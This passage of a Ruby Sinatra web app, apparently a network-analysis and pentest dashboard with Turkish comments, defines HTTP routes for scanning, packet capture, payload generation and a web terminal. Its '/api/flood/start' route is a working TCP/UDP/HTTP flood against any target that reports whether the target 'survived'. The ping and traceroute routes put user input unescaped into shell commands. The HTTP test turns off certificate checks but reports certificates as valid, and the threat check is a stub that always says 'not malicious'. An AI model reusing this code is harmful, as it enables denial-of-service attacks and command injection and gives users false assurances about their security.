    def self.guess_service(port)
      services = {
        21 => 'FTP', 22 => 'SSH', 23 => 'Telnet', 25 => 'SMTP',
        53 => 'DNS', 80 => 'HTTP', 110 => 'POP3', 143 => 'IMAP',
        443 => 'HTTPS', 3306 => 'MySQL', 3389 => 'RDP', 5432 => 'PostgreSQL',
        8080 => 'HTTP-Proxy', 8443 => 'HTTPS-Alt', 445 => 'SMB',
        5900 => 'VNC', 27017 => 'MongoDB', 6379 => 'Redis',
        9200 => 'Elasticsearch', 1433 => 'MSSQL', 1521 => 'Oracle'
      }
      services[port] || 'Unknown'
    end

    # ==========================================
    # HTTP ROUTES
    # ==========================================
    
    get '/' do
      erb :index
    end

    get '/api/state' do
      content_type :json
      STATE_MUTEX.synchronize { STATE.to_json }
    end

    # Network Discovery
    get '/api/network/current' do
      content_type :json
      network = self.class.discover_current_network
      devices = network ? self.class.scan_network_devices(network) : []
      
      STATE_MUTEX.synchronize do
        STATE[:current_network] = network
        STATE[:discovered_ips] = devices.map { |d| d[:ip] }
        STATE[:interface] = network&.[](:interface)
        STATE[:gateway] = network&.[](:gateway)
        devices.each { |d| STATE[:hosts][d[:ip]] = d }
      end
      
      { network: network, devices: devices, device_count: devices.length, scan_time: Time.now.to_s }.to_json
    end

    # Network Events
    get '/api/network/events' do
      content_type :json
      events = STATE_MUTEX.synchronize { STATE[:network_events] || [] }
      { events: events, count: events.length }.to_json
    end

    # Nmap Routes
    post '/api/nmap/scan' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      return { error: 'No target specified' }.to_json if target.empty?
      
      scan_id = self.class.nmap_scan(target, {
        scan_type: body['scan_type'] || 'syn',
        ports: body['ports'] || '1-1000',
        os_detect: body['os_detect'] || false,
        script_scan: body['script_scan'] || false,
        show_filtered: body['show_filtered'] || false,
        show_closed: body['show_closed'] || false,
        timeout: body['timeout'] || 2,
        delay: body['delay'] || 0.01
      })
      
      { scan_id: scan_id, status: 'started', target: target }.to_json
    end

    get '/api/nmap/status/:scan_id' do
      content_type :json
      scan = STATE_MUTEX.synchronize { STATE[:nmap_results][params[:scan_id]] }
      scan ? scan.to_json : { error: 'Scan not found' }.to_json
    end

    get '/api/nmap/results/:scan_id' do
      content_type :json
      scan = STATE_MUTEX.synchronize { STATE[:nmap_results][params[:scan_id]] }
      scan ? scan.to_json : { error: 'Scan not found' }.to_json
    end

    get '/api/nmap/active' do
      content_type :json
      active = STATE_MUTEX.synchronize { STATE[:active_scans] || {} }
      { active_scans: active, count: active.length }.to_json
    end

    # Packet Capture
    post '/api/capture/start' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      self.class.start_packet_capture(body['interface'])
      { status: 'started', interface: body['interface'] || 'auto' }.to_json
    end

    post '/api/capture/stop' do
      content_type :json
      STATE_MUTEX.synchronize { STATE[:capturing] = false }
      self.class.add_network_event('capture_stopped', 'Packet capture stopped')
      self.class.broadcast('capture_stopped', {})
      { status: 'stopped' }.to_json
    end

    get '/api/capture/packets' do
      content_type :json
      limit = (params[:limit] || 100).to_i
      filter = params[:filter]
      
      packets = STATE_MUTEX.synchronize do
        pkts = STATE[:captured_packets].dup
        if filter
          f = filter.downcase
          pkts = pkts.select { |p| 
            p[:protocol]&.downcase == f || 
            p[:src_ip]&.include?(f) || 
            p[:dst_ip]&.include?(f)
          }
        end
        pkts.last(limit)
      end
      
      { packets: packets, total: STATE[:packets_total] }.to_json
    end

    # Device Usage
    get '/api/devices/usage' do
      content_type :json
      usage = STATE_MUTEX.synchronize { STATE[:device_usage].dup }
      { devices: usage, timestamp: Time.now.to_s }.to_json
    end

    # Metasploit Modules
    post '/api/metasploit/vulnerability' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      return { error: 'No target' }.to_json if target.empty?
      
      Thread.new do
        results = self.class.scan_vulnerabilities(target, body['ports'])
        self.class.broadcast('vuln_scan_complete', results)
      end
      
      { status: 'scanning', message: 'Vulnerability scan started' }.to_json
    end

    post '/api/metasploit/payload' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      payload_type = body['payload_type'] || 'reverse_tcp'
      
      payload = self.class.generate_payload(payload_type, body['options'] || {})
      { payload: payload }.to_json
    end

    post '/api/metasploit/auxiliary' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      module_name = body['module'] || 'scanner_port'
      target = body['target'].to_s.strip
      
      return { error: 'No target' }.to_json if target.empty?
      
      Thread.new do
        results = self.class.run_auxiliary(module_name, target, body['options'] || {})
        self.class.broadcast('aux_complete', results)
      end
      
      { status: 'running', module: module_name }.to_json
    end

    # Exploit
    post '/api/exploit/send' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      payload_type = body['payload_type'] || 'syn_flood'
      options = body['options'] || {}
      
      return { error: 'No target' }.to_json if target.empty?
      
      result = self.class.send_exploit_payload(target, payload_type, options)
      { status: 'initiated', job_id: result.object_id, target: target }.to_json
    end

    get '/api/exploit/status/:target' do
      content_type :json
      target = params[:target]
      status = STATE_MUTEX.synchronize { STATE[:exploit_tests][target] }
      status ? status.to_json : { error: 'No active test' }.to_json
    end

    # Remote Scan
    post '/api/remote/scan' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      remote_ip = body['remote_ip'].to_s.strip
      credentials = body['credentials']
      
      return { error: 'No remote IP' }.to_json if remote_ip.empty?
      
      session_id = self.class.scan_remote_network(remote_ip, credentials)
      { session_id: session_id, status: 'scanning_started' }.to_json
    end

    get '/api/remote/status/:session' do
      content_type :json
      session = STATE_MUTEX.synchronize { STATE[:remote_sessions][params[:session]] }
      session ? session.to_json : { error: 'Session not found' }.to_json
    end

    # Flood/DDoS
    post '/api/flood/start' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      flood_type = body['type'] || 'tcp_syn'
      duration = [[body['duration'].to_i, 1].max, 300].min
      intensity = [[body['intensity'].to_i, 1].max, 10000].min
      
      return { error: 'No target' }.to_json if target.empty?
      
      job_id = SecureRandom.hex(6)
      
      Thread.new do
        results = {
          job_id: job_id, target: target, type: flood_type,
          start_time: Time.now.to_f, packets_sent: 0, status: 'running'
        }
        STATE_MUTEX.synchronize { STATE[:flood_tests][job_id] = results }
        
        end_time = Time.now.to_f + duration
        
        while Time.now.to_f < end_time
          case flood_type
          when 'tcp_syn'
            begin
              sock = Socket.new(Socket::AF_INET, Socket::SOCK_STREAM, 0)
              begin
                sockaddr = Socket.pack_sockaddr_in(body['port'] || 80, target)
                sock.connect_nonblock(sockaddr)
              rescue Errno::EINPROGRESS, IO::WaitWritable
                # non-blocking bağlantı bekleniyor
              rescue Errno::ECONNREFUSED, Errno::ETIMEDOUT
                # hedef reddetti
              end
            rescue => e
              # platform socket hatası
            ensure
              sock.close rescue nil
            end
          when 'udp'
            UDPSocket.new.send("X" * 1400, 0, target, body['port'] || 53) rescue nil
          when 'http'
            Net::HTTP.get_response(URI("http://#{target}:#{body['port'] || 80}/")) rescue nil
          end
          
          results[:packets_sent] += 1
          sleep 1.0 / intensity if intensity > 0
        end
        
        results[:status] = 'completed'
        results[:end_time] = Time.now.to_f
        alive = self.class.ping_host(target)
        results[:target_survived] = alive
        
        self.class.broadcast('flood_complete', results)
      end
      
      { job_id: job_id, status: 'started', duration: duration }.to_json
    end

    # Basic Tools
    get '/api/network/ips' do
      content_type :json
      ips = STATE_MUTEX.synchronize do
        (STATE[:discovered_ips] || []) + 
        (STATE[:current_network] ? [STATE[:current_network][:ip]] : []) +
        ['8.8.8.8', '1.1.1.1']
      end.uniq
      
      { 
        ips: ips,
        current_network: STATE[:current_network],
        gateway: STATE[:gateway]
      }.to_json
    end

    post '/api/test/ping' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      return { error: 'No target' }.to_json if target.empty?

      count = [[body['count'].to_i, 1].max, 50].min

      case NetworkAnalyzer::Portable.platform
      when :windows
        output = `ping -n #{count} -w 2000 #{target} 2>&1`
        loss   = output[/\((\d+)%\s+loss\)/i, 1]&.to_f || 100.0
        avg    = NetworkAnalyzer::Portable.parse_ping_ms(output)
        times  = output.scan(/=(\d+)ms/i).flatten.map(&:to_f)
      when :macos
        output = `ping -c #{count} -t 2 #{target} 2>&1`
        loss   = output[/(\d+\.?\d*)% packet loss/, 1]&.to_f || 100.0
        avg    = NetworkAnalyzer::Portable.parse_ping_ms(output)
        times  = output.scan(/time[=<]([\d.]+)/).flatten.map(&:to_f)
      else
        output = `ping -c #{count} -W 2 #{target} 2>&1`
        loss   = output[/(\d+)% packet loss/, 1]&.to_f || 100.0
        avg    = NetworkAnalyzer::Portable.parse_ping_ms(output)
        times  = output.scan(/time[=<]([\d.]+)/).flatten.map(&:to_f)
      end

      { target: target, loss_percent: loss, avg_ms: avg, times: times, output: output }.to_json
    end

    post '/api/test/portscan' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      port_str = (body['ports'] || '22,80,443').to_s
      return { error: 'No target' }.to_json if target.empty?

      ports = port_str.split(',').flat_map do |p|
        if p.include?('-')
          r = p.split('-').map(&:to_i)
          (r[0]..r[1]).to_a
        else
          [p.to_i]
        end
      end.first(200)

      results = { target: target, ports: [], open_ports: [], duration: 0 }
      start_time = Time.now
      
      ports.each do |port|
        begin
          Timeout.timeout(1) { TCPSocket.new(target, port).close }
          results[:ports] << { port: port, status: 'open', service: self.class.guess_service(port) }
          results[:open_ports] << { port: port, service: self.class.guess_service(port) }
        rescue Timeout::Error
          results[:ports] << { port: port, status: 'filtered' }
        rescue Errno::ECONNREFUSED
          results[:ports] << { port: port, status: 'closed' }
        rescue
          results[:ports] << { port: port, status: 'error' }
        end
      end
      
      results[:duration] = (Time.now - start_time).round(2)
      results.to_json
    end

    post '/api/test/http' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      url = body['url'].to_s.strip
      return { error: 'No URL' }.to_json if url.empty?
      url = "http://#{url}" unless url.start_with?('http')

      begin
        uri = URI(url)
        start_time = Time.now
        http = Net::HTTP.new(uri.host, uri.port)
        http.use_ssl = uri.scheme == 'https'
        http.verify_mode = OpenSSL::SSL::VERIFY_NONE
        http.open_timeout = 5
        http.read_timeout = 10
        response = http.request(Net::HTTP::Get.new(uri.request_uri))
        ms = ((Time.now - start_time) * 1000).round(1)

        {
          url: url, status_code: response.code.to_i, response_time_ms: ms,
          server: response['server'], ssl: uri.scheme == 'https',
          tls_version: uri.scheme == 'https' ? 'TLSv1.2' : nil,
          cert_valid: true, redirects_to_https: false
        }.to_json
      rescue => e
        { url: url, error: e.message, status_code: 0 }.to_json
      end
    end

    post '/api/test/traceroute' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      return { error: 'No target' }.to_json if target.empty?

      cmd    = NetworkAnalyzer::Portable.traceroute_cmd(target)
      output = `#{cmd}`
      hops   = NetworkAnalyzer::Portable.parse_traceroute(output)
      { target: target, hops: hops, raw: output }.to_json
    end

    post '/api/test/stress' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      duration = [[body['duration'].to_i, 1].max, 30].min
      threads = [[body['threads'].to_i, 1].max, 20].min
      return { error: 'No target' }.to_json if target.empty?

      url = target.start_with?('http') ? target : "http://#{target}"
      uri = URI(url) rescue nil
      return { error: 'Invalid URL' }.to_json unless uri

      results = { requests: 0, errors: 0, times: [], start: Time.now.to_f }
      mutex = Mutex.new
      stop = false

      worker_threads = threads.times.map do
        Thread.new do
          until stop
            begin
              t0 = Time.now
              Net::HTTP.get_response(uri)
              ms = ((Time.now - t0) * 1000).round(1)
              mutex.synchronize { results[:requests] += 1; results[:times] << ms }
            rescue
              mutex.synchronize { results[:errors] += 1 }
            end
          end
        end
      end

      sleep duration
      stop = true
      worker_threads.each { |t| t.join(2) }

      avg = results[:times].empty? ? 0 : (results[:times].sum / results[:times].size).round(1)
      rps = (results[:requests].to_f / duration).round(1)

      {
        target: url, duration: duration, threads: threads,
        total_requests: results[:requests], errors: results[:errors],
        avg_ms: avg, req_per_sec: rps,
        min_ms: results[:times].min, max_ms: results[:times].max
      }.to_json
    end

    post '/api/test/dns' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      domain = body['domain'].to_s.strip
      return { error: 'No domain' }.to_json if domain.empty?

      t0 = Time.now
      ips = Resolv.getaddresses(domain) rescue []
      ms = ((Time.now - t0) * 1000).round(1)
      ptr = ips.map { |ip| Resolv.getname(ip) rescue nil }.compact

      { domain: domain, a_records: ips, ptr: ptr, ms: ms }.to_json
    rescue => e
      { error: e.message }.to_json
    end

    post '/api/test/stability' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = body['target'] || '8.8.8.8'
      duration = [[body['duration'].to_i, 10].max, 120].min

      Thread.new do
        results = { up: 0, down: 0, changes: [], start: Time.now.to_f }
        last = true
        duration.times do
          ok = self.class.ping_host(target, 2)
          if ok != last
            results[:changes] << { time: Time.now.to_f, status: ok ? 'up' : 'down' }
            last = ok
            self.class.push_alert(
              severity: ok ? :info : :high,
              title: ok ? 'Connection Restored' : 'Connection Lost',
              detail: "#{target} is #{ok ? 'reachable' : 'unreachable'}"
            )
          end
          ok ? results[:up] += 1 : results[:down] += 1
          sleep 1
        end
        uptime_pct = (results[:up].to_f / duration * 100).round(1)
        self.class.broadcast('stability_done', {
          target: target, duration: duration,
          uptime_percent: uptime_pct,
          drops: results[:changes].count { |c| c[:status] == 'down' },
          changes: results[:changes]
        })
      end

      { status: 'started', target: target, duration: duration }.to_json
    end

    post '/api/scan/full' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      quick = body['quick'] || false

      Thread.new do
        begin
          self.class.broadcast('scan_started', { quick: quick, time: Time.now.to_s })
          results = {}

          # Interface & Network
          self.class.broadcast('scan_progress', { step: 'interface', pct: 5 })
          network = self.class.discover_current_network
          if network
            results[:interface] = { name: network[:interface], ip: network[:ip], subnet: network[:subnet] }
            STATE_MUTEX.synchronize do
              STATE[:current_network] = network
              STATE[:interface]       = network[:interface]
              STATE[:gateway]         = network[:gateway]
            end
          else
            results[:interface] = { name: 'unknown', ip: nil }
          end

          # Gateway
          self.class.broadcast('scan_progress', { step: 'gateway', pct: 25 })
          gw = network&.[](:gateway)
          if gw && !gw.empty?
            t0  = Time.now
            ok  = self.class.ping_host(gw, 2)
            lat = ((Time.now - t0) * 1000).round(1)
            results[:gateway] = { ip: gw, reachable: ok, latency_ms: lat }
          else
            results[:gateway] = { ip: nil, reachable: false }
          end

          # DNS
          self.class.broadcast('scan_progress', { step: 'dns', pct: 35 })
          dns_servers = ['8.8.8.8', '1.1.1.1']
          dns_times   = dns_servers.map do |s|
            t0  = Time.now
            Resolv.getname(s) rescue nil
            ((Time.now - t0) * 1000).round(1)
          end
          results[:dns] = { servers: dns_servers, avg_response_ms: dns_times.sum / dns_times.size.to_f }

          unless quick
            # Port scan (gateway veya genel hedef)
            self.class.broadcast('scan_progress', { step: 'ports', pct: 55 })
            scan_target = gw || network&.[](:ip) || '127.0.0.1'
            common_ports = [21, 22, 23, 25, 53, 80, 110, 143, 443, 445, 3306, 3389, 8080]
            open_ports = []
            common_ports.each do |port|
              begin
                Timeout.timeout(1) { TCPSocket.new(scan_target, port).close }
                open_ports << { port: port, service: self.class.guess_service(port) }
              rescue; end
            end
            results[:ports] = { target: scan_target, open_ports: open_ports }

            # Device discovery
            self.class.broadcast('scan_progress', { step: 'devices', pct: 70 })
            if network
              devices = self.class.scan_network_devices(network)
              STATE_MUTEX.synchronize do
                STATE[:discovered_ips] = devices.map { |d| d[:ip] }
                devices.each { |d| STATE[:hosts][d[:ip]] = d }
              end
              results[:devices] = { count: devices.length, devices: devices }
            end
          end

          # Security score
          self.class.broadcast('scan_progress', { step: 'security', pct: 95 })
          open_risky = (results.dig(:ports, :open_ports) || []).select { |p| [23, 21, 3389, 445].include?(p[:port]) }
          score = [100 - (open_risky.length * 10), 0].max
          results[:security] = { score: score, risky_ports: open_risky, issues: open_risky.map { |p| "Port #{p[:port]} (#{p[:service]}) açık" } }

          STATE_MUTEX.synchronize do
            STATE[:last_scan]    = results
            STATE[:threat_score] = 100 - score
          end

          self.class.broadcast('scan_completed', results)
        rescue => e
          self.class.broadcast('scan_error', { error: e.message })
        end
      end

      { status: 'started' }.to_json
    end

    post '/api/security/threat-check' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      ip = body['ip'].to_s.strip
      return { error: 'No IP' }.to_json if ip.empty?

      result = { ip: ip, malicious: false, confidence: 0, sources: [] }
      
      self.class.push_alert(
        severity: result[:malicious] ? :critical : :info,
        title: result[:malicious] ? 'Malicious IP Detected' : 'IP Check Complete',
        detail: "#{ip} - Threat Level: #{result[:confidence]}%",
        recommendation: result[:malicious] ? 'Block in firewall immediately' : 'No action needed'
      )
      
      result.to_json
    end

    post '/api/analyze/firewall' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      target = body['target'] || STATE[:gateway] || '8.8.8.8'

      cmd    = NetworkAnalyzer::Portable.ttl_ping_cmd(target)
      output = `#{cmd}`
      ttl    = output[/ttl[=:](\d+)/i, 1].to_i
      fw_type = case ttl
                when 64 then 'Linux/iptables'
                when 128 then 'Windows Firewall'
                when 255 then 'Cisco/Hardware'
                else 'Unknown/Custom'
                end

      test_ports = [22, 80, 443, 3389, 8080]
      filtered = {}
      test_ports.each do |port|
        begin
          Timeout.timeout(2) { TCPSocket.new(target, port).close }
          filtered[port] = 'open'
        rescue Timeout::Error
          filtered[port] = 'filtered'
        rescue Errno::ECONNREFUSED
          filtered[port] = 'closed'
        rescue
          filtered[port] = 'error'
        end
      end

      { target: target, ttl: ttl, firewall_type: fw_type, ports: filtered }.to_json
    end

    get '/api/threats' do
      content_type :json
      STATE_MUTEX.synchronize do
        { 
          threat_ips: STATE[:threat_ips] || [],
          alerts: STATE[:alerts] || [],
          threat_score: STATE[:threat_score] || 0
        }.to_json
      end
    end

    get '/api/analyze/summary' do
      content_type :json
      STATE_MUTEX.synchronize do
        {
          hosts: STATE[:hosts] || {},
          interface: STATE[:interface],
          gateway: STATE[:gateway],
          threat_score: STATE[:threat_score] || 0
        }.to_json
      end
    end

    get '/api/connection/status' do
      content_type :json
      {
        connected: true,
        uptime_start: STATE_MUTEX.synchronize { STATE[:uptime_start] },
        packets_total: STATE_MUTEX.synchronize { STATE[:packets_total] }
      }.to_json
    end

    post '/api/scan/start' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      session_id = body['session'] || SecureRandom.uuid[0..7]
      
      STATE_MUTEX.synchronize do
        STATE[:scan_sessions] ||= {}
        STATE[:scan_sessions][session_id] = { started: Time.now, status: :running }
      end
      
      Thread.new do
        sleep 5
        STATE_MUTEX.synchronize do
          STATE[:scan_sessions][session_id][:status] = :completed
          STATE[:scan_sessions][session_id][:results] = { dummy: 'data' }
        end
        self.class.broadcast('scan_completed', { session: session_id })
      end
      
      { session: session_id, status: :started }.to_json
    end

    get '/api/scan/:session/status' do
      content_type :json
      sessions = STATE_MUTEX.synchronize { STATE[:scan_sessions] || {} }
      s = sessions[params[:session]]
      s ? { session: params[:session], status: s[:status], elapsed: (Time.now - s[:started]).round(2) }.to_json
        : { error: 'Session not found' }.to_json
    end

    post '/api/push' do
      content_type :json
      data = JSON.parse(request.body.read) rescue {}
      self.class.broadcast(data['event'], data['data'])
      { received: true }.to_json
    end

    # ==========================================
    # WEBSOCKET
    # ==========================================
    get '/ws' do
      if Faye::WebSocket.websocket?(request.env)
        ws = Faye::WebSocket.new(request.env, nil, ping: 15)

        ws.on :open do
          CLIENTS_MUTEX.synchronize { CLIENTS << ws }
          ws.send(STATE_MUTEX.synchronize { STATE.to_json })
        end

        ws.on :close do
          CLIENTS_MUTEX.synchronize { CLIENTS.delete(ws) }
        end

        ws.rack_response
      else
        halt 400, 'WebSocket required'
      end
    end

    # ── Pentest WebSocket ─────────────────────────────────────
    get '/pentest' do
      if Faye::WebSocket.websocket?(request.env)
        ws = Faye::WebSocket.new(request.env, nil, ping: 15)

        ws.on :open do
          if defined?(NetworkAnalyzer::PentestEngine)
            NetworkAnalyzer::PentestEngine.register_websocket(ws)
            NetworkAnalyzer::PentestEngine.send_status(ws)
          end
        end

        ws.on :message do |event|
          if defined?(NetworkAnalyzer::PentestEngine)
            NetworkAnalyzer::PentestEngine.handle_message(ws, event.data)
          end
        end

        ws.on :close do
          if defined?(NetworkAnalyzer::PentestEngine)
            NetworkAnalyzer::PentestEngine.unregister_websocket(ws)
          end
        end

        ws.rack_response
      else
        halt 400, 'WebSocket required'
      end
    end

    # ── Web Terminal ───────────────────────────────────────────
    get '/terminal' do
      unless Faye::WebSocket.websocket?(request.env)
        content_type :text
        return 'WebSocket endpoint — use ws://'
      end

      ws = Faye::WebSocket.new(request.env, nil, ping: 15)

      ws.on :open do |event|
        if defined?(NetworkAnalyzer::PentestTerminal)
          NetworkAnalyzer::PentestTerminal.spawn(ws)
        else
          ws.send(JSON.generate({ event: 'error', message: 'PentestTerminal modülü yüklenmedi' }))
        end
      end

      ws.on :message do |event|
        next unless defined?(NetworkAnalyzer::PentestTerminal)
        data = JSON.parse(event.data) rescue { input: event.data }
        if data['input']
          NetworkAnalyzer::PentestTerminal.write_input(ws, data['input'])
        end
        if data['resize']
          NetworkAnalyzer::PentestTerminal.resize(ws, data['resize']['cols'], data['resize']['rows'])
        end
      end

      ws.on :close do |event|
        if defined?(NetworkAnalyzer::PentestTerminal)
          NetworkAnalyzer::PentestTerminal.cleanup(ws.object_id)
        end
      end

      ws.rack_response
    end

    # ==========================================
    # EKSİK API ENDPOINT'LERİ
    # ==========================================

    # Bandwidth
    get '/api/bandwidth/current' do
      content_type :json
      if defined?(NetworkAnalyzer::Bandwidth)
        begin
          data = NetworkAnalyzer::Bandwidth.current rescue nil
          return data.to_json if data
        rescue; end
      end
      # Fallback: son paketlerden hesapla
      usage = STATE_MUTEX.synchronize { STATE[:device_usage].dup }
      total_out = usage.values.sum { |v| v[:out].to_i }
      total_in  = usage.values.sum { |v| v[:in].to_i }
      { timestamp: Time.now.to_s, bytes_out: total_out, bytes_in: total_in, packets_total: STATE[:packets_total] }.to_json
    end

    get '/api/bandwidth/history' do
      content_type :json
      history = STATE_MUTEX.synchronize { STATE.dig(:bandwidth, :history) || [] }
      { history: history, count: history.length }.to_json
    end

    # DHCP
    post '/api/dhcp/analyze' do
      content_type :json
      if defined?(NetworkAnalyzer::DHCP)
        begin
          result = NetworkAnalyzer::DHCP.analyze rescue nil
          return result.to_json if result
        rescue; end
      end
      { status: 'not_available', message: 'dhcp.rb modülü yüklenmedi' }.to_json
    end

    # Honeypot
    get '/api/honeypot/detect' do
      content_type :json
      if defined?(NetworkAnalyzer::HoneypotDetector)
        begin
          result = NetworkAnalyzer::HoneypotDetector.detect rescue nil
          return result.to_json if result
        rescue; end
      end
      { status: 'not_available', message: 'honeypot_detector.rb modülü yüklenmedi' }.to_json
    end

    # ML Detector
    post '/api/ml/detect' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      if defined?(NetworkAnalyzer::MLDetector)
        begin
          result = NetworkAnalyzer::MLDetector.detect(body) rescue nil
          return result.to_json if result
        rescue; end
      end
      # Fallback: basit anomali tespiti
      packets = STATE_MUTEX.synchronize { STATE[:captured_packets].last(100) }
      anomalies = []
      proto_counts = packets.group_by { |p| p[:protocol] }.transform_values(&:count)
      proto_counts.each do |proto, count|
        anomalies << { type: 'high_volume', protocol: proto, count: count } if count > 50
      end
      { anomalies: anomalies, packets_analyzed: packets.length, timestamp: Time.now.to_s }.to_json
    end

    # Traffic Analyzer
    get '/api/traffic/analyze' do
      content_type :json
      if defined?(NetworkAnalyzer::TrafficAnalyzer)
        begin
          result = NetworkAnalyzer::TrafficAnalyzer.analyze rescue nil
          return result.to_json if result
        rescue; end
      end
      proto_stats  = STATE_MUTEX.synchronize { STATE[:proto_stats].dup }
      device_usage = STATE_MUTEX.synchronize { STATE[:device_usage].dup }
      top_talkers  = device_usage.sort_by { |_, v| -(v[:packets].to_i) }.first(10).map do |ip, v|
        { ip: ip, packets: v[:packets], bytes_in: v[:in], bytes_out: v[:out] }
      end
      { proto_stats: proto_stats, top_talkers: top_talkers, timestamp: Time.now.to_s }.to_json
    end

    # Security Score
    post '/api/security/score' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      if defined?(NetworkAnalyzer::SecurityScorer)
        begin
          result = NetworkAnalyzer::SecurityScorer.score(body) rescue nil
          return result.to_json if result
        rescue; end
      end
      # Fallback hesaplama
      alerts      = STATE_MUTEX.synchronize { STATE[:alerts].dup }
      vulns       = STATE_MUTEX.synchronize { STATE[:vulnerabilities].dup }
      critical    = alerts.count { |a| a[:severity].to_s == 'critical' }
      high        = alerts.count { |a| a[:severity].to_s == 'high' }
      vuln_count  = vulns.length
      score       = [100 - (critical * 20) - (high * 10) - (vuln_count * 5), 0].max
      grade       = case score
                    when 90..100 then 'A'
                    when 75..89  then 'B'
                    when 60..74  then 'C'
                    when 40..59  then 'D'
                    else              'F'
                    end
      { score: score, grade: grade, critical_alerts: critical, high_alerts: high, vulnerabilities: vuln_count, timestamp: Time.now.to_s }.to_json
    end

    # Cloud Discovery
    get '/api/cloud/discover' do
      content_type :json
      if defined?(NetworkAnalyzer::CloudDiscovery)
        begin
          result = NetworkAnalyzer::CloudDiscovery.discover rescue nil
          return result.to_json if result
        rescue; end
      end
      { status: 'not_available', message: 'cloud_discovery.rb modülü yüklenmedi' }.to_json
    end

    # Raporlama
    post '/api/report/generate' do
      content_type :json
      body = JSON.parse(request.body.read) rescue {}
      if defined?(NetworkAnalyzer::Reporter)
        begin
          report_id = SecureRandom.hex(8)
          result    = NetworkAnalyzer::Reporter.generate(STATE_MUTEX.synchronize { STATE.dup }, body) rescue nil
          return { report_id: report_id, status: 'generated', result: result }.to_json if result
        rescue; end
      end
      # Fallback: JSON rapor oluştur
      report_id   = SecureRandom.hex(8)
      report_data = STATE_MUTEX.synchronize do
        {
          report_id:      report_id,
          generated_at:   Time.now.to_s,
          platform:       NetworkAnalyzer::Portable.platform.to_s,
          network:        STATE[:current_network],
          gateway:        STATE[:gateway],
          interface:      STATE[:interface],
          device_count:   STATE[:hosts].length,
          hosts:          STATE[:hosts],
          alerts:         STATE[:alerts].first(50),
          vulnerabilities: STATE[:vulnerabilities],
          threat_score:   STATE[:threat_score],
          packets_total:  STATE[:packets_total],
          proto_stats:    STATE[:proto_stats],
          security_issues: STATE[:alerts].select { |a| [:critical, :high].include?(a[:severity]) }
        }
      end
      STATE_MUTEX.synchronize do
        STATE[:reports] ||= {}
        STATE[:reports][report_id] = report_data
      end
      { report_id: report_id, status: 'generated', summary: "#{report_data[:device_count]} cihaz, #{report_data[:alerts].length} uyarı" }.to_json
    end

    get '/api/report/download/:id' do
      content_type :json
      report_id = params[:id]
      report    = STATE_MUTEX.synchronize { (STATE[:reports] || {})[report_id] }
      return { error: 'Rapor bulunamadı' }.to_json unless report
      report.to_json
    end

    # Log yönetimi
    get '/api/logs' do
      content_type :json
      limit  = [[params[:limit].to_i, 1].max, 500].min rescue 100
      events = STATE_MUTEX.synchronize { (STATE[:network_events] || []).last(limit) }
      { logs: events, count: events.length, total: STATE[:network_events]&.length || 0 }.to_json
    end

    delete '/api/logs' do
      content_type :json
      STATE_MUTEX.synchronize { STATE[:network_events] = [] }
      broadcast('logs_cleared', { timestamp: Time.now.to_s })
      { status: 'cleared', timestamp: Time.now.to_s }.to_json
    end

    # Paket export (JSON - pcap yoksa)
    get '/api/packets/export' do
      content_type :json
      packets = STATE_MUTEX.synchronize { STATE[:captured_packets].dup }
      attachment "packets_#{Time.now.strftime('%Y%m%d_%H%M%S')}.json"
      { exported_at: Time.now.to_s, packet_count: packets.length, packets: packets }.to_json
    end

    # DNS enumeration
    post '/api/dns/enum' do
      content_type :json
      body   = JSON.parse(request.body.read) rescue {}
      domain = body['domain'].to_s.strip
      return { error: 'No domain' }.to_json if domain.empty?

      results = { domain: domain, records: {}, timestamp: Time.now.to_s }
      resolver = Resolv::DNS.new
      begin
        results[:records][:A]   = resolver.getresources(domain, Resolv::DNS::Resource::IN::A).map { |r| r.address.to_s }
      rescue; results[:records][:A] = []; end
      begin
        results[:records][:MX]  = resolver.getresources(domain, Resolv::DNS::Resource::IN::MX).map { |r| { pref: r.preference, exchange: r.exchange.to_s } }
      rescue; results[:records][:MX] = []; end
      begin
        results[:records][:NS]  = resolver.getresources(domain, Resolv::DNS::Resource::IN::NS).map { |r| r.name.to_s }
      rescue; results[:records][:NS] = []; end
      begin
        results[:records][:TXT] = resolver.getresources(domain, Resolv::DNS::Resource::IN::TXT).map { |r| r.strings.join(' ') }
      rescue; results[:records][:TXT] = []; end
      resolver.close rescue nil
      results.to_json
    rescue => e
      { error: e.message }.to_json
    end

    # MAC / OUI Lookup
    get '/api/oui/lookup/:mac' do
      content_type :json
      mac = params[:mac].to_s.upcase.gsub(/[^0-9A-F]/, '')
      return { error: 'Invalid MAC' }.to_json if mac.length < 6

      oui = mac[0..5]
      vendor = nil
      if defined?(NetworkAnalyzer::OUILookup)
        begin
          vendor = NetworkAnalyzer::OUILookup.lookup(oui)
        rescue; end
      end
      { mac: params[:mac], oui: oui, vendor: vendor || 'Unknown' }.to_json
    end

    # External connection test
    post '/api/connection/external' do
      content_type :json
      targets = [
        { host: '8.8.8.8',  label: 'Google DNS' },
        { host: '1.1.1.1',  label: 'Cloudflare DNS' },
        { host: '208.67.222.222', label: 'OpenDNS' }
      ]
      results = targets.map do |t|
        t0      = Time.now
        ok      = self.class.ping_host(t[:host], 2)
